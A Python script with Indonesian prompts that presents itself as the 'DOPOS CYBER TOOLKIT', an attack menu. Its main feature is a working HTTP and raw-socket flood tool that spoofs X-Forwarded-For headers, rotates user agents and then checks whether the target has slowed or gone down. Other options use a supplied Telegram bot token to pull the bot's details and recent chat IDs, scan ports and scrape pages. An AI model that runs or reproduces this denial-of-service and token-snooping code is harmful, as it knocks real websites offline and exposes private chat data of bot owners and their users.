import os
import sys
import time
import random
import requests
import threading
from urllib.parse import urlparse, urljoin
import socket
import ssl
import hashlib
try:
    from colorama import init, Fore, Back, Style
    init(autoreset=True)
    CYAN = Fore.CYAN
    BLUE = Fore.BLUE
    LIGHT_BLUE = Fore.LIGHTBLUE_EX
    GREEN = Fore.GREEN
    RED = Fore.RED
    YELLOW = Fore.YELLOW
    WHITE = Fore.WHITE
    MAGENTA = Fore.MAGENTA
except ImportError:
    CYAN = BLUE = LIGHT_BLUE = GREEN = RED = YELLOW = WHITE = MAGENTA = ""

import warnings
import urllib3
warnings.filterwarnings("ignore", category=urllib3.exceptions.InsecureRequestWarning)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Daftar user agents yang lebih banyak
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6164.98 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6164.98 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6164.98 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6164.98 Mobile Safari/537.36",
]

# Path yang lebih banyak untuk serangan
random_paths = [
    '/', '/index.html', '/home', '/admin', '/login', '/search', '/about',
    '/contact', '/products', '/news', '/blog', '/forum', '/shop',
    '/user', '/profile', '/dashboard', '/settings', '/upload',
    '/api', '/json', '/xml', '/rss', '/sitemap.xml',
    '/help', '/terms', '/privacy', '/cart', '/checkout', '/order'
]

# Fungsi membersihkan layar
def clear_screen():
    try:
        os.system('cls' if os.name == 'nt' else 'clear')
    except:
        print("\n" * 50)

# Progress bar yang lebih cepat
def progress_bar(progress, total, width=50):
    percent = (progress / total) * 100
    filled = int(width * progress // total)
    bar = '█' * filled + '░' * (width - filled)
    return f"{CYAN}[{bar}] {percent:.1f}%"

# Animasi loading ultra cepat
def ultra_loading(text, duration=1):
    print(f"{CYAN}[⚡] {text}", end="")
    start_time = time.time()
    symbols = ["⣾", "⣽", "⣻", "⢿", "⡿", "⣟", "⣯", "⣷"]
    i = 0
    while time.time() - start_time < duration:
        elapsed = time.time() - start_time
        print(f"\r{CYAN}[⚡] {text} {symbols[i % len(symbols)]} {progress_bar(elapsed, duration)}", end="")
        time.sleep(0.1)
        i += 1
    print(f"\r{GREEN}[✓] {text} BERHASIL!{WHITE}")

# Header yang lebih agresif
def show_header():
    clear_screen()
    print(f"""
{RED}╔══════════════════════════════════════════════════════════════╗
║  {CYAN}██████╗ ███████╗ █████╗ ██╗  ██╗███████╗██████╗ {RED}           ║
║  {CYAN}██╔══██╗██╔════╝██╔══██╗██║ ██╔╝██╔════╝██╔══██╗{RED}           ║
║  {CYAN}██████╔╝█████╗  ███████║█████╔╝ █████╗  ██████╔╝{RED}           ║
║  {CYAN}██╔══██╗██╔══╝  ██╔══██║██╔═██╗ ██╔══╝  ██╔══██╗{RED}           ║
║  {CYAN}██║  ██║███████╗██║  ██║██║  ██╗███████╗██║  ██║{RED}           ║
║  {CYAN}╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝{RED}           ║
╚═════════════════════════════════════════════════════════════════
{LIGHT_BLUE}               DOPOS CYBER TOOLKIT v4.0 ULTRA
{RED}═════════════════════════════════════════════════════════════════
{CYAN}[+] Status: {GREEN}ULTRA BRUTAL READY{CYAN}     [+] Mode: {RED}INSTANT IMPACT{CYAN}
{RED}═════════════════════════════════════════════════════════════════
""")

# Logging yang lebih detail
def log_to_file(message):
    try:
        with open('dopos_ultra_log.txt', 'a', encoding='utf-8') as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {message}\n")
    except:
        pass

# Fungsi parse target yang lebih baik
def parse_target(target):
    parsed = urlparse(target)
    domain = parsed.hostname or parsed.netloc.split(':')[0]
    path = parsed.path if parsed.path else '/'
    port = parsed.port or (443 if parsed.scheme == 'https' else 80)
    return domain, path, port

# Kontrol kecepatan yang FIXED
class SpeedController:
    def __init__(self, target_rps_per_thread):
        self.target_rps = target_rps_per_thread
        self.min_delay = 1.0 / target_rps_per_thread if target_rps_per_thread > 0 else 0
        
    def wait_if_needed(self, last_request_time):
        current_time = time.time()
        elapsed = current_time - last_request_time
        if elapsed < self.min_delay:
            time.sleep(self.min_delay - elapsed)

# 1. DODOS SERANG ULTRA (Enhanced HTTP Flood dengan KECEPATAN TETAP)
def dodos_serang_ultra():
    show_header()
    print(f"{RED}[1] DODOS SERANG ULTRA - INSTANT IMPACT MODE")
    print(f"{BLUE}═════════════════════════════════════════════════════════════════")
    
    target = input(f"{CYAN}[?] Masukkan URL target: {WHITE}")
    try:
        duration = int(input(f"{CYAN}[?] Durasi serangan (detik, 1-30): {WHITE}"))
        threads = int(input(f"{CYAN}[?] Jumlah thread (10-100): {WHITE}"))
        rps_per_thread = int(input(f"{CYAN}[?] RPS per thread (1-10): {WHITE}"))
        
        if threads < 10 or threads > 100:
            raise ValueError("Jumlah thread harus antara 10 dan 100")
        if duration <= 0 or duration > 30:
            raise ValueError("Durasi harus antara 1 dan 30 detik")
        if rps_per_thread < 1 or rps_per_thread > 10:
            raise ValueError("RPS per thread harus antara 1 dan 10")
            
    except ValueError as e:
        print(f"{RED}[!] Input tidak valid: {str(e)}")
        input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")
        return
    
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    
    domain, path, port = parse_target(target)
    
    print(f"\n{RED}[!] MEMULAI SERANGAN ULTRA DENGAN KECEPATAN TETAP...")
    print(f"{YELLOW}[!] Target: {WHITE}{target}")
    print(f"{YELLOW}[!] Domain: {WHITE}{domain}")
    print(f"{YELLOW}[!] Port: {WHITE}{port}")
    print(f"{YELLOW}[!] Durasi: {WHITE}{duration} detik")
    print(f"{YELLOW}[!] Thread: {WHITE}{threads}")
    print(f"{YELLOW}[!] RPS/Thread: {WHITE}{rps_per_thread}")
    print(f"{YELLOW}[!] Total RPS Target: {WHITE}{threads * rps_per_thread}")
    print(f"{RED}[!] DAMPAK: KECEPATAN TETAP TERJAGA!")
    
    log_to_file(f"ULTRA ATTACK STARTED: {target} | Duration: {duration}s | Threads: {threads} | RPS/Thread: {rps_per_thread}")
    
    request_count = {'success': 0, 'failed': 0, 'start_time': time.time()}
    lock = threading.Lock()
    attack_active = True
    
    def ultra_http_attack(thread_id):
        session = requests.Session()
        session.trust_env = False
        speed_controller = SpeedController(rps_per_thread)
        last_request_time = time.time()
        
        while attack_active and time.time() - request_count['start_time'] < duration:
            try:
                headers = {
                    'User-Agent': random.choice(user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1',
                    'Cache-Control': 'max-age=0',
                    'Referer': target,
                    'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                }
                
                attack_url = target + random.choice(random_paths)
                method = random.choice(['GET', 'POST', 'HEAD'])
                
                if method == 'POST':
                    data = {'data': ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=100))}
                    response = session.request(method, attack_url, headers=headers, data=data, timeout=2, verify=False, allow_redirects=True)
                else:
                    response = session.request(method, attack_url, headers=headers, timeout=2, verify=False, allow_redirects=True)
                
                with lock:
                    request_count['success'] += 1
                
                # Real-time update setiap 10 requests
                if request_count['success'] % 10 == 0:
                    elapsed = time.time() - request_count['start_time']
                    current_rps = request_count['success'] / elapsed if elapsed > 0 else 0
                    print(f"\r{CYAN}[⚡] Requests: {GREEN}{request_count['success']}{CYAN} | Current RPS: {RED}{current_rps:.0f}{CYAN} | Failed: {YELLOW}{request_count['failed']}{WHITE}", end="")
                
            except Exception as e:
                with lock:
                    request_count['failed'] += 1
            finally:
                # Kontrol kecepatan yang FIXED
                speed_controller.wait_if_needed(last_request_time)
                last_request_time = time.time()
    
    def ultra_socket_attack(thread_id):
        speed_controller = SpeedController(rps_per_thread)
        last_request_time = time.time()
        
        while attack_active and time.time() - request_count['start_time'] < duration:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                
                if port == 443:
                    context = ssl.create_default_context()
                    context.check_hostname = False
                    context.verify_mode = ssl.CERT_NONE
                    s = context.wrap_socket(s, server_hostname=domain)
                
                s.connect((domain, port))
                
                # Send request
                request = f"GET {path}?{random.randint(100000,9999999)} HTTP/1.1\r\n"
                request += f"Host: {domain}\r\n"
                request += f"User-Agent: {random.choice(user_agents)}\r\n"
                request += f"Accept: */*\r\n"
                request += f"X-Forwarded-For: {random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}\r\n"
                request += "Connection: close\r\n\r\n"
                
                s.send(request.encode())
                s.close()
                
                with lock:
                    request_count['success'] += 1
                
            except:
                with lock:
                    request_count['failed'] += 1
            finally:
                # Kontrol kecepatan yang FIXED
                speed_controller.wait_if_needed(last_request_time)
                last_request_time = time.time()
    
    # Start attack
    ultra_loading("Memulai serangan ultra dengan kecepatan tetap", 1)
    start_time = time.time()
    
    # Start threads - bagi menjadi HTTP dan Socket
    thread_list = []
    for i in range(threads):
        if i % 2 == 0:
            thread = threading.Thread(target=ultra_http_attack, args=(i,))
        else:
            thread = threading.Thread(target=ultra_socket_attack, args=(i,))
        thread.daemon = True
        thread.start()
        thread_list.append(thread)
    
    # Progress monitoring dengan update kecepatan REAL
    last_count = 0
    last_time = time.time()
    
    while time.time() - start_time < duration:
        elapsed = time.time() - start_time
        remaining = duration - elapsed
        
        # Hitung RPS real-time
        current_count = request_count['success']
        current_time = time.time()
        time_diff = current_time - last_time
        instant_rps = (current_count - last_count) / time_diff if time_diff > 0 else 0
        
        last_count = current_count
        last_time = current_time
        
        total_rps = current_count / elapsed if elapsed > 0 else 0
        
        print(f"\r{CYAN}[⏱] {progress_bar(elapsed, duration)} | Requests: {GREEN}{current_count}{CYAN} | Instant RPS: {RED}{instant_rps:.0f}{CYAN} | Avg RPS: {MAGENTA}{total_rps:.0f}{CYAN} | Time left: {YELLOW}{remaining:.1f}s{WHITE}", end="")
        time.sleep(0.5)
    
    attack_active = False
    time.sleep(1)  # Allow final requests to complete
    
    total_time = time.time() - start_time
    total_requests = request_count['success']
    avg_rps = total_requests / total_time if total_time > 0 else 0
    
    print(f"\n\n{GREEN}[✓] SERANGAN ULTRA SELESAI!")
    print(f"{RED}[!] KECEPATAN TETAP TERBUKTI!")
    print(f"{CYAN}[+] Total Requests: {GREEN}{total_requests:,}")
    print(f"{CYAN}[+] Average RPS: {RED}{avg_rps:.0f}")
    print(f"{CYAN}[+] Failed Requests: {YELLOW}{request_count['failed']}")
    print(f"{CYAN}[+] Total Time: {WHITE}{total_time:.2f} detik")
    print(f"{CYAN}[+] Target RPS: {WHITE}{threads * rps_per_thread}")
    print(f"{CYAN}[+] Efficiency: {GREEN}{(avg_rps / (threads * rps_per_thread) * 100) if threads * rps_per_thread > 0 else 0:.1f}%")
    
    log_to_file(f"ULTRA ATTACK COMPLETED: {total_requests:,} requests | {avg_rps:.0f} RPS | {total_time:.2f}s | Efficiency: {(avg_rps / (threads * rps_per_thread) * 100) if threads * rps_per_thread > 0 else 0:.1f}%")
    
    # Impact verification
    ultra_loading("Memverifikasi dampak serangan", 1)
    
    try:
        start_check = time.time()
        response = requests.get(target, timeout=5, verify=False)
        response_time = time.time() - start_check
        
        if response.status_code == 200:
            if response_time > 3:
                print(f"{GREEN}[✓] DAMPAK TERBUKTI! Target sangat lambat: {response_time:.2f}s")
                log_to_file(f"IMPACT CONFIRMED: Slow response {response_time:.2f}s")
            else:
                print(f"{YELLOW}[!] Target masih merespon normal: {response_time:.2f}s")
                log_to_file(f"Target still responding: {response_time:.2f}s")
        else:
            print(f"{GREEN}[✓] DAMPAK TERBUKTI! Status code: {response.status_code}")
            log_to_file(f"IMPACT CONFIRMED: Status code {response.status_code}")
            
    except requests.exceptions.Timeout:
        print(f"{GREEN}[✓] DAMPAK MAXIMAL! Target timeout!")
        log_to_file("MAX IMPACT: Target timeout")
    except requests.exceptions.ConnectionError:
        print(f"{GREEN}[✓] DAMPAK MAXIMAL! Target tidak bisa diakses!")
        log_to_file("MAX IMPACT: Target connection error")
    except Exception as e:
        print(f"{YELLOW}[!] Error selama verifikasi: {str(e)}")
        log_to_file(f"Verification error: {str(e)}")
    
    input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")

# 2. LACAK TOKEN BOT ULTRA (FIXED)
def lacak_token_bot_ultra():
    show_header()
    print(f"{CYAN}[2] LACAK TOKEN BOT ULTRA - INSTANT ANALYSIS")
    print(f"{BLUE}═════════════════════════════════════════════════════════════════")
    
    token = input(f"{CYAN}[?] Masukkan token BOT: {WHITE}").strip()
    if not token:
        print(f"{RED}[!] Token tidak boleh kosong!")
        input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")
        return
    
    ultra_loading("Menganalisis token secara instan", 1)
    log_to_file(f"ULTRA BOT ANALYSIS: {token[:15]}...")
    
    try:
        # Get bot info
        url = f"https://api.telegram.org/bot{token}/getMe"
        response = requests.get(url, timeout=10, verify=False)
        
        if response.status_code == 200:
            data = response.json()
            if data['ok']:
                bot_info = data['result']
                
                print(f"\n{GREEN}[✓] TOKEN VALID - DATA LENGKAP!")
                print(f"{BLUE}═════════════════════════════════════════════════════════════════")
                print(f"{CYAN}║ {'Nama BOT'.ljust(18)} : {GREEN}{bot_info['first_name']}")
                print(f"{CYAN}║ {'Username'.ljust(18)} : {GREEN}@{bot_info['username']}")
                print(f"{CYAN}║ {'ID BOT'.ljust(18)} : {GREEN}{bot_info['id']}")
                print(f"{CYAN}║ {'Tipe'.ljust(18)} : {GREEN}{'Bot' if bot_info.get('is_bot', True) else 'User'}")
                print(f"{CYAN}║ {'Dapat Bergabung Group'.ljust(18)} : {GREEN}{'Ya' if bot_info.get('can_join_groups', False) else 'Tidak'}")
                print(f"{CYAN}║ {'Baca Pesan Group'.ljust(18)} : {GREEN}{'Ya' if bot_info.get('can_read_all_group_messages', False) else 'Tidak'}")
                print(f"{CYAN}║ {'Inline Mode'.ljust(18)} : {GREEN}{'Ya' if bot_info.get('supports_inline_queries', False) else 'Tidak'}")
                print(f"{BLUE}═════════════════════════════════════════════════════════════════")
                
                log_to_file(f"BOT DATA: @{bot_info['username']} | ID: {bot_info['id']} | Name: {bot_info['first_name']}")
                
                # Get additional info
                ultra_loading("Mengambil data tambahan", 1)
                
                # Get updates
                try:
                    updates_url = f"https://api.telegram.org/bot{token}/getUpdates"
                    updates_response = requests.get(updates_url, timeout=10, verify=False)
                    
                    if updates_response.status_code == 200:
                        updates_data = updates_response.json()
                        if updates_data.get('result'):
                            print(f"\n{RED}[!] CHAT AKTIF TERDETEKSI:")
                            print(f"{BLUE}═════════════════════════════════════════════════════════════════")
                            for i, update in enumerate(updates_data['result'][:5]):
                                if 'message' in update:
                                    chat = update['message']['chat']
                                    chat_type = chat.get('type', 'unknown')
                                    chat_name = chat.get('first_name', chat.get('title', 'Unknown'))
                                    print(f"{YELLOW}║ {chat_type.upper().ljust(8)} : ID {chat['id']} | {chat_name[:30]}")
                                    if i < 4:  # Batasi output
                                        log_to_file(f"ACTIVE CHAT: {chat_type} ID {chat['id']} | {chat_name}")
                            print(f"{BLUE}═════════════════════════════════════════════════════════════════")
                        else:
                            print(f"{YELLOW}[!] Tidak ada chat aktif yang ditemukan")
                except Exception as e:
                    print(f"{YELLOW}[!] Tidak bisa mengambil data chat: {str(e)}")
                
                print(f"\n{RED}[⚠] PERINGATAN: Semua data token telah diambil!")
                print(f"{RED}[⚠] Token ini sekarang dalam pengawasan!")
                
            else:
                print(f"\n{RED}[!] TOKEN INVALID - RESPONSE NOT OK!")
                log_to_file("Token invalid - response not ok")
        else:
            print(f"\n{RED}[!] TOKEN TIDAK VALID! Status: {response.status_code}")
            log_to_file(f"Token check failed: Status {response.status_code}")
            
    except requests.exceptions.RequestException as e:
        print(f"\n{RED}[!] ERROR KONEKSI: {str(e)}")
        log_to_file(f"Bot analysis connection error: {str(e)}")
    except Exception as e:
        print(f"\n{RED}[!] ERROR: {str(e)}")
        log_to_file(f"Bot analysis error: {str(e)}")
    
    input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")

# 3. AMBIL DATA HTML ULTRA (FIXED)
def ambil_html_ultra():
    show_header()
    print(f"{CYAN}[3] AMBIL DATA HTML ULTRA - INSTANT SCRAPING")
    print(f"{BLUE}═════════════════════════════════════════════════════════════════")
    
    url = input(f"{CYAN}[?] Masukkan URL target: {WHITE}").strip()
    if not url:
        print(f"{RED}[!] URL tidak boleh kosong!")
        input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")
        return
        
    if not url.startswith(('http://', 'https://')):
        url = 'http://' + url
    
    ultra_loading("Membypass proteksi secara instan", 1)
    log_to_file(f"ULTRA HTML SCRAPING: {url}")
    
    try:
        session = requests.Session()
        session.trust_env = False
        
        headers = {
            'User-Agent': random.choice(user_agents),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache',
        }
        
        response = session.get(url, headers=headers, timeout=10, verify=False)
        
        if response.status_code == 200:
            ultra_loading("Menganalisis struktur HTML", 1)
            
            content = response.text
            
            # Quick analysis
            forms_count = content.count('<form')
            inputs_count = content.count('<input')
            links_count = content.count('<a href')
            scripts_count = content.count('<script')
            images_count = content.count('<img')
            
            # Find title
            title_start = content.find('<title>')
            title_end = content.find('</title>')
            title = content[title_start+7:title_end] if title_start != -1 and title_end != -1 else 'No Title'
            
            # Find meta description
            desc_start = content.find('<meta name="description" content="')
            desc = "Not found"
            if desc_start != -1:
                desc_start += 33
                desc_end = content.find('"', desc_start)
                desc = content[desc_start:desc_end] if desc_end != -1 else "Not found"
            
            print(f"\n{GREEN}[✓] DATA HTML BERHASIL DIAMBIL!")
            print(f"{BLUE}═════════════════════════════════════════════════════════════════")
            print(f"{CYAN}║ {'Judul Halaman'.ljust(20)} : {GREEN}{title[:50]}")
            print(f"{CYAN}║ {'Deskripsi'.ljust(20)} : {GREEN}{desc[:60]}")
            print(f"{CYAN}║ {'Status Code'.ljust(20)} : {GREEN}{response.status_code}")
            print(f"{CYAN}║ {'Ukuran Konten'.ljust(20)} : {GREEN}{len(content):,} bytes")
            print(f"{CYAN}║ {'Jumlah Form'.ljust(20)} : {GREEN}{forms_count}")
            print(f"{CYAN}║ {'Jumlah Input'.ljust(20)} : {GREEN}{inputs_count}")
            print(f"{CYAN}║ {'Jumlah Link'.ljust(20)} : {GREEN}{links_count}")
            print(f"{CYAN}║ {'Jumlah Script'.ljust(20)} : {GREEN}{scripts_count}")
            print(f"{CYAN}║ {'Jumlah Gambar'.ljust(20)} : {GREEN}{images_count}")
            print(f"{BLUE}═════════════════════════════════════════════════════════════════")
            
            # Save to file
            try:
                filename = f"html_data_{hashlib.md5(url.encode()).hexdigest()[:8]}.txt"
                with open(filename, 'w', encoding='utf-8') as f:
                    f.write(f"URL: {url}\n")
                    f.write(f"Date: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                    f.write(f"Title: {title}\n")
                    f.write(f"Description: {desc}\n")
                    f.write(f"Size: {len(content)} bytes\n")
                    f.write(f"Forms: {forms_count}\n")
                    f.write(f"Inputs: {inputs_count}\n")
                    f.write(f"Links: {links_count}\n")
                    f.write(f"Scripts: {scripts_count}\n")
                    f.write(f"Images: {images_count}\n")
                    f.write("\n" + "="*50 + "\n")
                    f.write(content[:5000] + "\n... [CONTENT TRUNCATED] ...")
                
                print(f"{GREEN}[✓] Data disimpan di: {filename}")
                log_to_file(f"HTML saved to {filename}")
            except Exception as e:
                print(f"{YELLOW}[!] Gagal menyimpan file: {str(e)}")
                
        else:
            print(f"{RED}[!] Gagal mengambil HTML. Status: {response.status_code}")
            log_to_file(f"HTML scraping failed: Status {response.status_code}")
            
    except requests.exceptions.RequestException as e:
        print(f"{RED}[!] ERROR KONEKSI: {str(e)}")
        log_to_file(f"HTML scraping connection error: {str(e)}")
    except Exception as e:
        print(f"{RED}[!] ERROR: {str(e)}")
        log_to_file(f"HTML scraping error: {str(e)}")
    
    input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")

# 4. SCAN PORT ULTRA (NEW METHOD)
def scan_port_ultra():
    show_header()
    print(f"{MAGENTA}[4] SCAN PORT ULTRA - INSTANT DISCOVERY")
    print(f"{BLUE}═════════════════════════════════════════════════════════════════")
    
    target = input(f"{CYAN}[?] Masukkan host/domain: {WHITE}").strip()
    if not target:
        print(f"{RED}[!] Target tidak boleh kosong!")
        input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")
        return
    
    try:
        port_range = input(f"{CYAN}[?] Range port (contoh: 1-100): {WHITE}").strip()
        if '-' in port_range:
            start_port, end_port = map(int, port_range.split('-'))
        else:
            start_port = 1
            end_port = int(port_range)
            
        if start_port < 1 or end_port > 65535 or start_port > end_port:
            raise ValueError("Range port tidak valid")
            
    except ValueError as e:
        print(f"{RED}[!] Input tidak valid: {str(e)}")
        input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")
        return
    
    ultra_loading("Memulai scan port ultra cepat", 1)
    log_to_file(f"ULTRA PORT SCAN: {target} | Ports: {start_port}-{end_port}")
    
    open_ports = []
    lock = threading.Lock()
    
    def scan_port(port):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((target, port))
            sock.close()
            
            if result == 0:
                with lock:
                    open_ports.append(port)
                return True
        except:
            pass
        return False
    
    # Multi-threaded scanning
    threads = []
    for port in range(start_port, end_port + 1):
        thread = threading.Thread(target=scan_port, args=(port,))
        thread.daemon = True
        thread.start()
        threads.append(thread)
        
        # Limit concurrent threads
        if len(threads) >= 50:
            for t in threads:
                t.join()
            threads = []
            
            # Progress update
            scanned = port - start_port + 1
            total = end_port - start_port + 1
            print(f"\r{CYAN}[🔍] Scanning: {progress_bar(scanned, total)} | Open: {GREEN}{len(open_ports)}{CYAN} ports{WHITE}", end="")
    
    # Wait for remaining threads
    for t in threads:
        t.join()
    
    print(f"\n\n{GREEN}[✓] SCAN PORT SELESAI!")
    print(f"{BLUE}═════════════════════════════════════════════════════════════════")
    
    if open_ports:
        open_ports.sort()
        print(f"{GREEN}[+] Port terbuka ditemukan: {len(open_ports)} port(s)")
        print(f"{CYAN}║ {', '.join(map(str, open_ports))}")
        
        # Service detection for common ports
        common_ports = {
            21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
            80: "HTTP", 110: "POP3", 143: "IMAP", 443: "HTTPS", 993: "IMAPS",
            995: "POP3S", 3306: "MySQL", 3389: "RDP", 5432: "PostgreSQL",
            27017: "MongoDB", 6379: "Redis"
        }
        
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        print(f"{YELLOW}[!] Deteksi service untuk port umum:")
        for port in open_ports:
            if port in common_ports:
                print(f"{CYAN}║ Port {port}: {GREEN}{common_ports[port]}")
        
        log_to_file(f"PORT SCAN RESULTS: {len(open_ports)} open ports - {open_ports}")
    else:
        print(f"{RED}[!] Tidak ada port terbuka yang ditemukan")
        log_to_file("PORT SCAN: No open ports found")
    
    input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")

# Menu utama yang FIXED
def main_menu():
    while True:
        show_header()
        print(f"{CYAN}PILIH METODE SERANGAN ULTRA:")
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        print(f"{GREEN}[1] {RED}DODOS SERANG ULTRA - Instant Impact")
        print(f"{GREEN}[2] {CYAN}LACAK TOKEN BOT ULTRA - Instant Analysis") 
        print(f"{GREEN}[3] {YELLOW}AMBIL DATA HTML ULTRA - Instant Scraping")
        print(f"{GREEN}[4] {MAGENTA}SCAN PORT ULTRA - Instant Discovery")
        print(f"{GREEN}[0] {RED}KELUAR")
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        
        choice = input(f"{CYAN}[?] Pilih opsi (0-4): {WHITE}").strip()
        
        if choice == '1':
            dodos_serang_ultra()
        elif choice == '2':
            lacak_token_bot_ultra()
        elif choice == '3':
            ambil_html_ultra()
        elif choice == '4':
            scan_port_ultra()
        elif choice == '0':
            print(f"\n{RED}[!] Keluar dari program...")
            break
        else:
            print(f"{RED}[!] Pilihan tidak valid!")
            input(f"{CYAN}[+] Tekan Enter untuk melanjutkan...")

# Run program
if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print(f"\n{RED}[!] Program dihentikan oleh user")
    except Exception as e:
        print(f"\n{RED}[!] Error: {str(e)}")